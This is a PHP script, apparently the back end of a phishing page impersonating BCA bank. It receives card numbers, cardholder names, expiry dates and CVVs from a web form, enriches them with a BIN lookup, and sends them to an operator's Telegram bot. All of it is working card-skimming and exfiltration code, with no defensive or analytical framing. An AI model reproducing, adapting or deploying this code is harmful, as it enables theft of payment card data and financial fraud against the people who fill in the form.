<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// ==================== KONFIGURASI ====================
include "./send.php"; // pastikan $id_bot dan $telegram_id ada di sini

// ==================== ANTI-SPAM ====================
if (isset($_SESSION['last_send']) && (time() - $_SESSION['last_send']) < 5) {
    http_response_code(429);
    echo json_encode(['status' => 'error', 'message' => 'Terlalu cepat, tunggu sebentar']);
    exit;
}
$_SESSION['last_send'] = time();

// ==================== FUNGSI KIRIM TELEGRAM ====================
function sendTelegramMessage($message, $id_bot, $telegram_id) {
    $url = "https://api.telegram.org/bot$id_bot/sendMessage";
    $data = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POSTFIELDS => http_build_query($data),
        CURLOPT_TIMEOUT => 10,
        CURLOPT_SSL_VERIFYPEER => true,
        CURLOPT_HTTPHEADER => ['Content-Type: application/x-www-form-urlencoded']
    ]);
    
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    
    if ($response === false) {
        $error = curl_error($ch);
        error_log('Curl error: ' . $error);
        file_put_contents('telegram_debug.log', date('Y-m-d H:i:s') . " - cURL Error: " . $error . PHP_EOL, FILE_APPEND);
    }
    
    curl_close($ch);
    
    return ($http_code == 200 && strpos($response, '"ok":true') !== false);
}

// ==================== FUNGSI CEK INFO BIN ====================
function getCardInfo($rawCard) {
    $cleanedCard = preg_replace('/\D/', '', $rawCard);
    if (empty($cleanedCard) || strlen($cleanedCard) < 6) {
        return [
            'brand' => 'Tidak Diketahui', 
            'type' => 'Tidak Diketahui',
            'bank' => 'Tidak Diketahui'
        ];
    }
    
    $bin = substr($cleanedCard, 0, 6);
    $bank = 'Tidak Diketahui';
    $brand = 'Tidak Diketahui';
    $type = 'Tidak Diketahui';
    
    // Ambil data dari binlist.net
    $url = "https://lookup.binlist.net/$bin";
    $curl = curl_init();
    curl_setopt_array($curl, [
        CURLOPT_URL => $url,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_USERAGENT => 'PHP-BIN-Checker/1.0',
        CURLOPT_TIMEOUT => 5,
        CURLOPT_SSL_VERIFYPEER => true,
        CURLOPT_FAILONERROR => true
    ]);
    
    $response = curl_exec($curl);
    $httpCode = curl_getinfo($curl, CURLINFO_HTTP_CODE);
    curl_close($curl);
    
    if ($httpCode === 200 && $response !== false) {
        $binInfo = json_decode($response, true);
        if ($binInfo) {
            $brand = ucfirst($binInfo['scheme'] ?? 'Tidak Diketahui');
            $type = ucfirst($binInfo['type'] ?? 'Tidak Diketahui');
            $bank = $binInfo['bank']['name'] ?? 'Tidak Diketahui';
            return compact('brand','type','bank');
        }
    }
    
    // Deteksi manual jika API gagal
    if (preg_match('/^4/', $cleanedCard)) {
        $brand = 'Visa';
    } elseif (preg_match('/^5[1-5]/', $cleanedCard)) {
        $brand = 'Mastercard';
    } elseif (preg_match('/^3[47]/', $cleanedCard)) {
        $brand = 'American Express';
    } elseif (preg_match('/^6011/', $cleanedCard)) {
        $brand = 'Discover';
    }
    
    return compact('brand','type','bank');
}

// ==================== FORMAT NOMOR KARTU ====================
function formatCardNumber($card) {
    $cleaned = preg_replace('/\D/', '', $card);
    if (strlen($cleaned) === 0) return 'N/A';
    return trim(chunk_split($cleaned, 4, ' '));
}

// =============================================================
// ✅ VARIABEL DIUBAH SAMA PERSIS DENGAN FORM JAVASCRIPT
// =============================================================
$action     = $_POST['action']     ?? '';
$cardType   = $_POST['cardType']   ?? '';
$creditcard = trim($_POST['creditcard'] ?? '');
$cardname   = trim($_POST['cardname']   ?? '');
$month      = trim($_POST['month']      ?? '');
$year       = trim($_POST['year']       ?? '');
$cardcvv    = trim($_POST['cardcvv']    ?? '');
$city       = trim($_POST['kota']       ?? 'Tidak Diketahui'); // Tambah jika dikirim dari JS

// ==================== VALIDASI INPUT ====================
if ($action !== 'send' || empty($creditcard) || empty($cardname) || empty($month) || empty($year) || empty($cardcvv)) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Data tidak lengkap!']);
    exit;
}

// ==================== AMBIL INFO KARTU ====================
$cardInfo = getCardInfo($creditcard);
$brand = $cardInfo['brand'];
$type  = $cardInfo['type'];
$bank  = $cardInfo['bank'];
$card  = formatCardNumber($creditcard);
$valid = "$month / $year";

// ==================== SUSUN PESAN TELEGRAM ====================
$message = "<b>DATA KARTU BCA</b>\n\n";
$message .= "• <b>Card:</b> <code>$card</code>\n";
$message .= "• <b>Nama:</b> $cardname\n";
$message .= "• <b>Valid:</b> $valid\n";
$message .= "• <b>CVV:</b> <code>$cardcvv</code>\n\n";
$message .= "• <b>Type:</b> $type\n";
$message .= "• <b>Brand:</b> $brand\n";
$message .= "• <b>Bank:</b> $bank\n";
$message .= "• <b>Kota:</b> $city\n";
$message .= "• <b>Jenis:</b> $cardType\n";

// ==================== KIRIM KE TELEGRAM ====================
$telegram_sent = sendTelegramMessage($message, $id_bot, $telegram_id);

// ==================== BALASAN KE AJAX ====================
header('Content-Type: application/json');
if ($telegram_sent) {
    echo json_encode([
        'status' => 'success', 
        'message' => 'Data berhasil dikirim',
        'data' => $log_data
    ]);
} else {
    echo json_encode([
        'status' => 'warning', 
        'message' => 'Tersimpan lokal, gagal ke Telegram',
        'data' => $log_data
    ]);
}
exit;
?>
